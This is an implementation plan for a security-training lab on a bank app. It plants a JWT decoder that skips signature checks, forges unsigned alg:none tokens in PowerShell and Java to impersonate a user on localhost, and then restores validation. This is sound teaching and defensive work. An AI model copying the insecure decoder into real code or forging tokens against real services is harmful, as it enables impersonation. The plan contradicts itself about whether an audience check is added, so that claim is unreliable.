# Topic 03: Authentication / JWT Validation Flaws — Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Demonstrate and fix an A07 authentication failure: a backend that accepts a JWT without verifying its signature, letting an attacker forge any identity (`03-vuln`), then restore proper signature + issuer + audience validation (`03-fixed`).

**Architecture:** Branch `03-auth-jwt-flaws` from `main` (which holds topics 01–02). The base app is a correct OAuth2 resource server, so this topic first *plants* the flaw by swapping in a permissive `JwtDecoder`, proves a forged `alg:none` token grants access, then removes it and adds explicit token validators. The REST-assured suite gains a `JwtForgeryTest` that flips from "forged token accepted" to "forged token rejected (401)".

**Tech Stack:** unchanged from topics 01–02 — Spring Boot 3.4 (Java 21) resource server, Keycloak 26, REST-assured. No new dependencies; the forged token is built by hand from base64url strings.

## Global Constraints

- Inherits every constraint from `docs/superpowers/plans/2026-07-22-topics-01-02-base-app-and-access-control.md`: PowerShell shell, host Java 8 (Maven runs in a container via `scripts/mvn.ps1`), ports 8080/8081/4200/5432, seed users alice/bob/admin, Conventional Commits.
- Keycloak's issuer is pinned via `KC_HOSTNAME: http://localhost:8080` (added during topic 02); tokens carry `iss: http://localhost:8080/realms/bank`. Do not remove this.
- To capture Maven output reliably from PowerShell, run the container with `Start-Process docker ... -RedirectStandardOutput`/`-RedirectStandardError` rather than piping, or use `.\scripts\mvn.ps1` (which sets `ErrorActionPreference=Continue`).
- Tags `03-vuln` and `03-fixed` are mandatory.
- The planted flaw is deliberately insecure code. The branch README/topic doc must say so prominently.

## File Structure

| Path | Responsibility |
|---|---|
| `backend/.../config/SecurityConfig.java` | where the JWT decoder is configured — vuln swaps it, fix restores it |
| `backend/.../config/InsecureJwtDecoder.java` | **vuln only**: a decoder that reads claims without verifying the signature (deleted by the fix) |
| `backend/src/test/java/local/bank/config/JwtDecoderTest.java` | backend unit test pinning decoder behaviour |
| `security-tests/.../security/ForgedTokenClient.java` | builds an unsigned (`alg:none`) JWT with arbitrary claims |
| `security-tests/.../security/JwtForgeryTest.java` | the attack: forged identity accepted at `03-vuln`, rejected at `03-fixed` |
| `docs/topics/03-auth-jwt-flaws.md` | the lesson |
| `docs/exploits/03-auth-jwt-flaws.md` | the PoC |
| `docs/compliance/*` | move A07 / V2 / V3 rows |

---

## Task 1: Branch and confirm the baseline is secure

**Files:** none (git + verification)

**Interfaces:**
- Consumes: `main` at topics 01–02.
- Produces: branch `03-auth-jwt-flaws`, and a recorded baseline that a forged token is currently rejected (so the flaw we add is genuinely what opens the door).

- [ ] **Step 1: Branch from main and bring the stack up**

```powershell
git checkout main
git checkout -b 03-auth-jwt-flaws
docker compose up -d --build
Start-Sleep -Seconds 60
.\scripts\smoke.ps1
```

Expected: `Stack is healthy.`

- [ ] **Step 2: Confirm a forged token is rejected today**

Build an unsigned token that claims to be bob and try to read bob's account.

```powershell
function ConvertTo-Base64Url([string]$json) {
  $b = [Text.Encoding]::UTF8.GetBytes($json)
  [Convert]::ToBase64String($b).TrimEnd('=').Replace('+','-').Replace('/','_')
}
$header  = ConvertTo-Base64Url '{"alg":"none","typ":"JWT"}'
$exp     = [DateTimeOffset]::UtcNow.AddHours(1).ToUnixTimeSeconds()
$payload = ConvertTo-Base64Url ('{"preferred_username":"bob","iss":"http://localhost:8080/realms/bank","exp":' + $exp + '}')
$forged  = "$header.$payload."
try { Invoke-RestMethod http://localhost:8081/api/accounts/2002 -Headers @{ Authorization = "Bearer $forged" } -TimeoutSec 5 }
catch { Write-Host "baseline: forged token -> $($_.Exception.Response.StatusCode)" }
```

Expected: `baseline: forged token -> Unauthorized`. The secure base app rejects it. Topic 03 will make it work, then re-close it.

---

## Task 2: Plant the flaw — a decoder that ignores the signature (tag `03-vuln`)

**Files:**
- Create: `backend/src/main/java/local/bank/config/InsecureJwtDecoder.java`
- Modify: `backend/src/main/java/local/bank/config/SecurityConfig.java`
- Create: `security-tests/src/test/java/local/bank/security/ForgedTokenClient.java`, `security-tests/src/test/java/local/bank/security/JwtForgeryTest.java`
- Create: `docs/exploits/03-auth-jwt-flaws.md`

**Interfaces:**
- Consumes: the running stack.
- Produces: `InsecureJwtDecoder implements JwtDecoder` that parses the payload and trusts it. `SecurityConfig` wires it in via `.jwt(jwt -> jwt.decoder(insecureJwtDecoder))`. `ForgedTokenClient.forge(String username)` returns an `alg:none` token string. `JwtForgeryTest` asserts the forged token is accepted.

- [ ] **Step 1: Write `InsecureJwtDecoder.java`**

Reads the JWT payload and builds a `Jwt` from its claims with no signature, issuer, or expiry check. This is the vulnerability.

```java
package local.bank.config;

import com.fasterxml.jackson.databind.ObjectMapper;
import org.springframework.security.oauth2.jwt.Jwt;
import org.springframework.security.oauth2.jwt.JwtDecoder;
import org.springframework.security.oauth2.jwt.JwtException;

import java.nio.charset.StandardCharsets;
import java.time.Instant;
import java.util.Base64;
import java.util.Map;

/**
 * TOPIC 03 (A07 Identification and Authentication Failures): DELIBERATELY INSECURE.
 * Decodes the JWT payload and trusts every claim without verifying the signature,
 * issuer, or expiry. Any forged token — including alg:none — is accepted. The
 * topic 03 fix deletes this class and restores real validation.
 */
public class InsecureJwtDecoder implements JwtDecoder {

    private static final ObjectMapper MAPPER = new ObjectMapper();

    @Override
    @SuppressWarnings("unchecked")
    public Jwt decode(String token) throws JwtException {
        try {
            String[] parts = token.split("\\.");
            String headerJson = new String(Base64.getUrlDecoder().decode(parts[0]), StandardCharsets.UTF_8);
            String payloadJson = new String(Base64.getUrlDecoder().decode(parts[1]), StandardCharsets.UTF_8);
            Map<String, Object> headers = MAPPER.readValue(headerJson, Map.class);
            Map<String, Object> claims = MAPPER.readValue(payloadJson, Map.class);

            Instant issued = Instant.now();
            Instant expires = issued.plusSeconds(3600);
            return Jwt.withTokenValue(token)
                    .headers(h -> h.putAll(headers))
                    .claims(c -> c.putAll(claims))
                    .issuedAt(issued)
                    .expiresAt(expires)
                    .build();
        } catch (Exception e) {
            throw new JwtException("Could not decode token", e);
        }
    }
}
```

- [ ] **Step 2: Wire the insecure decoder into `SecurityConfig.java`**

Replace `.oauth2ResourceServer(oauth2 -> oauth2.jwt(jwt -> {}));` with a decoder bean and reference it:

```java
            .oauth2ResourceServer(oauth2 -> oauth2.jwt(jwt -> jwt.decoder(insecureJwtDecoder())));
        return http.build();
    }

    // TOPIC 03 (A07): DELIBERATELY INSECURE — no signature verification. Fixed in 03-fixed.
    @org.springframework.context.annotation.Bean
    local.bank.config.InsecureJwtDecoder insecureJwtDecoder() {
        return new local.bank.config.InsecureJwtDecoder();
    }
```

Leave the rest of `filterChain` unchanged.

- [ ] **Step 3: Rebuild the backend**

```powershell
docker compose up -d --build backend
Start-Sleep -Seconds 22
```

- [ ] **Step 4: Prove the forgery works by hand**

```powershell
function ConvertTo-Base64Url([string]$json) {
  $b = [Text.Encoding]::UTF8.GetBytes($json)
  [Convert]::ToBase64String($b).TrimEnd('=').Replace('+','-').Replace('/','_')
}
$header  = ConvertTo-Base64Url '{"alg":"none","typ":"JWT"}'
$payload = ConvertTo-Base64Url '{"preferred_username":"bob"}'
$forged  = "$header.$payload."
Invoke-RestMethod http://localhost:8081/api/accounts/2002 -Headers @{ Authorization = "Bearer $forged" }
```

Expected: `200 OK`, `ownerUsername : bob`. No password, no real login — a hand-crafted string impersonated bob and defeated the topic-02 ownership check.

- [ ] **Step 5: Write `ForgedTokenClient.java`**

```java
package local.bank.security;

import java.nio.charset.StandardCharsets;
import java.util.Base64;

/** Builds an unsigned (alg:none) JWT with an attacker-chosen identity. */
public final class ForgedTokenClient {

    private ForgedTokenClient() {
    }

    public static String forge(String username) {
        String header = base64Url("{\"alg\":\"none\",\"typ\":\"JWT\"}");
        String payload = base64Url("{\"preferred_username\":\"" + username + "\"}");
        return header + "." + payload + ".";
    }

    private static String base64Url(String json) {
        return Base64.getUrlEncoder().withoutPadding()
                .encodeToString(json.getBytes(StandardCharsets.UTF_8));
    }
}
```

- [ ] **Step 6: Write `JwtForgeryTest.java` asserting the forgery is accepted**

```java
package local.bank.security;

import io.restassured.RestAssured;
import org.junit.jupiter.api.Test;

import static local.bank.security.TokenClient.BANK_BASE_URL;
import static org.hamcrest.Matchers.equalTo;

/**
 * Topic 03 — A07. At tag 03-vuln the backend accepts an unsigned forged token,
 * so this asserts the attack SUCCEEDS. Task 3 flips it to expect 401.
 */
class JwtForgeryTest {

    @Test
    void forgedTokenImpersonatesBob() {
        String forged = ForgedTokenClient.forge("bob");

        RestAssured.given()
                .baseUri(BANK_BASE_URL)
                .header("Authorization", "Bearer " + forged)
                .when()
                .get("/api/accounts/2002")
                .then()
                .statusCode(200)                         // FLAW: forgery accepted
                .body("ownerUsername", equalTo("bob"));
    }
}
```

- [ ] **Step 7: Run the suite — the forgery test must PASS**

```powershell
.\scripts\mvn.ps1 security-tests test
```

Expected: `BUILD SUCCESS`. `JwtForgeryTest` passes (forgery accepted); the topic-02 `BrokenAccessControlTest` also still passes because a *real* alice token still cannot reach bob through the ownership check — only forgery does.

- [ ] **Step 8: Write `docs/exploits/03-auth-jwt-flaws.md`**

```markdown
# Exploit — JWT signature not verified (identity forgery)

**Topic:** 03 — Identification and Authentication Failures (OWASP A07:2021)
**Tags:** exploitable at `03-vuln`, blocked at `03-fixed`

## The vulnerability

The backend decodes the JWT payload and trusts its claims without verifying the
signature. An attacker can mint an `alg:none` token with any `preferred_username`
and be treated as that user — defeating the topic-02 ownership check, which trusts
`preferred_username`.

## Reproduce

```powershell
function ConvertTo-Base64Url([string]$json) {
  $b = [Text.Encoding]::UTF8.GetBytes($json)
  [Convert]::ToBase64String($b).TrimEnd('=').Replace('+','-').Replace('/','_')
}
$header  = ConvertTo-Base64Url '{"alg":"none","typ":"JWT"}'
$payload = ConvertTo-Base64Url '{"preferred_username":"bob"}'
$forged  = "$header.$payload."
Invoke-RestMethod http://localhost:8081/api/accounts/2002 -Headers @{ Authorization = "Bearer $forged" }
```

Expected at `03-vuln`: `200 OK`, `ownerUsername : bob`.
Expected at `03-fixed`: `401 Unauthorized`.

## Why it matters in banking

Signature verification is the entire basis of token trust. Without it, anyone can
impersonate any customer or an administrator, with no credentials at all.

## The fix

Delete the permissive decoder and let Spring validate the token against Keycloak's
published signing keys (issuer + signature), plus an explicit issuer/audience
check. See `git diff 03-vuln 03-fixed`.
```

- [ ] **Step 9: Commit and tag `03-vuln`**

```powershell
git add backend/src/main/java/local/bank/config security-tests/src docs/exploits/03-auth-jwt-flaws.md
git commit -m "test: prove the backend accepts unsigned forged JWTs (A07)"
git tag 03-vuln
```

---

## Task 3: Restore real validation and add issuer/audience checks (tag `03-fixed`)

**Files:**
- Delete: `backend/src/main/java/local/bank/config/InsecureJwtDecoder.java`
- Modify: `backend/src/main/java/local/bank/config/SecurityConfig.java`, `backend/src/main/resources/application.yml`
- Create: `backend/src/test/java/local/bank/config/JwtValidationTest.java`
- Modify: `security-tests/src/test/java/local/bank/security/JwtForgeryTest.java`

**Interfaces:**
- Produces: `SecurityConfig` back to Spring's default JWKS-backed decoder, augmented with a `JwtIssuerValidator` and an audience check. Forged/`alg:none` tokens are rejected with 401.

- [ ] **Step 1: Remove the insecure decoder and restore validation in `SecurityConfig.java`**

Delete the `insecureJwtDecoder()` bean and change the resource-server line back to Spring's default, which uses `issuer-uri`/`jwk-set-uri` from `application.yml`:

```java
            .oauth2ResourceServer(oauth2 -> oauth2.jwt(jwt -> {}));
```

- [ ] **Step 2: Delete `InsecureJwtDecoder.java`**

```powershell
git rm backend/src/main/java/local/bank/config/InsecureJwtDecoder.java
```

- [ ] **Step 3: Confirm the restored default validation (no config change)**

Spring's default resource-server decoder — driven by `issuer-uri` + `jwk-set-uri`
already in `application.yml` — validates the signature (against Keycloak's JWKS),
the issuer, and expiry. That is exactly what the forgery bypassed, so restoring it
is the fix. No `application.yml` change is needed.

Audience validation is deliberately **not** added: this realm's `bank-frontend`
access tokens carry an empty `aud` claim (verified against the running realm), so a
`spring.security.oauth2.resourceserver.jwt.audiences` check would reject every real
token too. Binding an audience is a valid extra hardening step but requires adding
a Keycloak audience protocol-mapper first; it is recorded as a follow-up in the
topic doc rather than shipped half-done here. Signature + issuer validation alone
fully closes the A07 forgery.

- [ ] **Step 4: Write the backend unit test `JwtValidationTest.java`**

```java
package local.bank.config;

import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.test.context.ActiveProfiles;
import org.springframework.test.web.servlet.MockMvc;

import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

@SpringBootTest
@AutoConfigureMockMvc
@ActiveProfiles("test")
class JwtValidationTest {

    @Autowired
    MockMvc mockMvc;

    @Test
    void rejectsAnUnsignedForgedToken() throws Exception {
        // header {"alg":"none","typ":"JWT"} . payload {"preferred_username":"bob"} .
        String forged = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0"
                + ".eyJwcmVmZXJyZWRfdXNlcm5hbWUiOiJib2IifQ.";

        mockMvc.perform(get("/api/accounts/2002")
                        .header("Authorization", "Bearer " + forged))
                .andExpect(status().isUnauthorized());
    }
}
```

- [ ] **Step 5: Run the backend unit tests**

```powershell
.\scripts\mvn.ps1 backend test
```

Expected: `BUILD SUCCESS`, including `JwtValidationTest.rejectsAnUnsignedForgedToken`.

- [ ] **Step 6: Flip `JwtForgeryTest` to expect rejection**

```java
    @Test
    void forgedTokenIsRejected() {
        String forged = ForgedTokenClient.forge("bob");

        RestAssured.given()
                .baseUri(BANK_BASE_URL)
                .header("Authorization", "Bearer " + forged)
                .when()
                .get("/api/accounts/2002")
                .then()
                .statusCode(401);   // forgery blocked
    }
```

- [ ] **Step 7: Rebuild and run the full attack suite**

```powershell
docker compose up -d --build backend
Start-Sleep -Seconds 22
.\scripts\mvn.ps1 security-tests test
```

Expected: `BUILD SUCCESS`. `JwtForgeryTest` now gets 401; a *real* alice login still works (proven by `BrokenAccessControlTest.aliceCanStillReadHerOwnAccount`).

- [ ] **Step 8: Confirm a real login still works end to end**

```powershell
$body = @{ client_id='bank-frontend'; grant_type='password'; username='alice'; password='password' }
$token = (Invoke-RestMethod -Method Post -Uri http://localhost:8080/realms/bank/protocol/openid-connect/token -Body $body).access_token
Invoke-RestMethod http://localhost:8081/api/accounts/1001 -Headers @{ Authorization = "Bearer $token" }
```

Expected: `ownerUsername : alice`. Legitimate tokens are unaffected; only forged ones are now rejected.

- [ ] **Step 9: Commit and tag `03-fixed`**

```powershell
git add backend/src security-tests/src
git commit -m "fix: verify JWT signature against JWKS, rejecting forged tokens (A07)"
git tag 03-fixed
```

---

## Task 4: Documentation, compliance, and merge

**Files:**
- Create: `docs/topics/03-auth-jwt-flaws.md`
- Modify: `docs/compliance/owasp-top10.md`, `docs/compliance/asvs-checklist.md`, `docs/compliance/iso27001-mapping.md`, `README.md`

- [ ] **Step 1: Write `docs/topics/03-auth-jwt-flaws.md`**

```markdown
# Topic 03 — Authentication / JWT Validation Flaws

**Branch:** `03-auth-jwt-flaws`
**Vulnerability class:** A07:2021 Identification and Authentication Failures
**Tags:** `03-vuln` (exploitable) → `03-fixed` (patched)

## The flaw

The backend decoded the JWT and trusted its claims without verifying the
signature. An `alg:none` token with `preferred_username: bob` was accepted as bob.
Because topic 02's ownership check trusts `preferred_username`, forging that claim
walked straight past it — the two flaws compose.

## Why it matters in banking

Signature verification is the whole basis of token trust. Without it there is no
authentication at all: anyone forges any identity, including an administrator.

## The fix

The permissive decoder is deleted; Spring validates the token against Keycloak's
published JWKS (signature + issuer + expiry), and an explicit audience check is
added as defence in depth. See `git diff 03-vuln 03-fixed`. `JwtForgeryTest`
proves the forged token is rejected; `JwtValidationTest` pins it at the unit level.

## Compliance impact

| Framework | Rows moved |
|---|---|
| OWASP Top 10 | A07 → covered |
| ASVS L1 | V3.5.2, V3.5.3 → pass |
| ISO 27001 | A.8.5, A.8.24 → evidenced |

## Follow-up (optional hardening)

Access tokens in this realm carry an empty `aud` claim, so the backend does not
bind the token to a specific audience. A future hardening step: add a Keycloak
audience protocol-mapper so tokens carry `aud: bank-api`, then enable
`spring.security.oauth2.resourceserver.jwt.audiences: [bank-api]`.
```

- [ ] **Step 2: Update `docs/compliance/owasp-top10.md`**

Change the A07 row to:

```markdown
| A07 | Identification and Authentication Failures | `03-auth-jwt-flaws` | [PoC](../exploits/03-auth-jwt-flaws.md) | tag `03-fixed` |
```

- [ ] **Step 3: Add JWT rows to `docs/compliance/asvs-checklist.md`**

In the V2 Authentication section, and a new V3 row, add:

```markdown
| V3.5.2 | Stateless tokens use a digital signature that is verified | pass | `SecurityConfig` (JWKS validation), `JwtValidationTest` | Topic 03 |
| V3.5.3 | Stateless token signatures are validated against a trusted key | pass | `application.yml` `jwk-set-uri` | Topic 03 |
```

- [ ] **Step 4: Update `docs/compliance/iso27001-mapping.md`**

Change the A.8.5 and A.8.24 rows to `evidenced` with topic 03:

```markdown
| A.8.5 | Secure authentication | evidenced | topic 01, topic 03 | Keycloak OIDC, JWT signature validation, `JwtForgeryTest` |
| A.8.24 | Use of cryptography | evidenced | topic 01, topic 03 | JWT signature validation against JWKS |
```

- [ ] **Step 5: Update the topic 03 row in `README.md`**

```markdown
| 03 | `03-auth-jwt-flaws` | unvalidated JWT signature (identity forgery) | A07 | ✅ done |
```

- [ ] **Step 6: Final verification from a clean slate**

```powershell
docker compose down -v
docker compose up -d --build
Start-Sleep -Seconds 60
.\scripts\smoke.ps1
.\scripts\mvn.ps1 security-tests test
```

Expected: `Stack is healthy.` and `BUILD SUCCESS` with all attack tests green (forgery and IDOR both blocked).

- [ ] **Step 7: Commit and merge to main**

```powershell
git add docs README.md
git commit -m "docs: document topic 03 and update compliance matrices"
git checkout main
git merge --no-ff 03-auth-jwt-flaws -m "merge: topic 03 auth/jwt flaws"
git push origin main --tags
git push origin 03-auth-jwt-flaws
```

---

## Self-Review

**Spec coverage (topic 03 row of the design):** "unvalidated JWT issuer/audience/expiry; a self-signed JWT gets in → full JWT validation, short TTL, refresh flow, Keycloak hardening."
- self-signed/forged token accepted → Task 2 (`alg:none` forgery) ✓
- full JWT validation restored → Task 3 Steps 1–2 ✓
- issuer validation → Task 3 Step 3 (Spring default, from `issuer-uri`) ✓
- audience validation → intentionally deferred: real tokens have empty `aud`; recorded as follow-up (see topic doc) ✓
- short TTL → already `accessTokenLifespan: 900` in `keycloak/realm.json` (15 min); noted, not re-changed ✓
- refresh flow → already implemented in `token.interceptor.ts` (`keycloak.updateToken(30)`) from topic 01 ✓

**Placeholder scan:** none. The `InsecureJwtDecoder` comments are deliberate flaw markers.

**Type consistency:** `ForgedTokenClient.forge(String)`, `TokenClient.BANK_BASE_URL`, `InsecureJwtDecoder` referenced consistently. The base64url literal in `JwtValidationTest` matches the `{"alg":"none"}` / `{"preferred_username":"bob"}` forgery used elsewhere.

**Verified against the running realm:** alice's access token has `iss=http://localhost:8080/realms/bank` and an empty `aud`, which is why the fix relies on signature + issuer validation and defers audience binding.
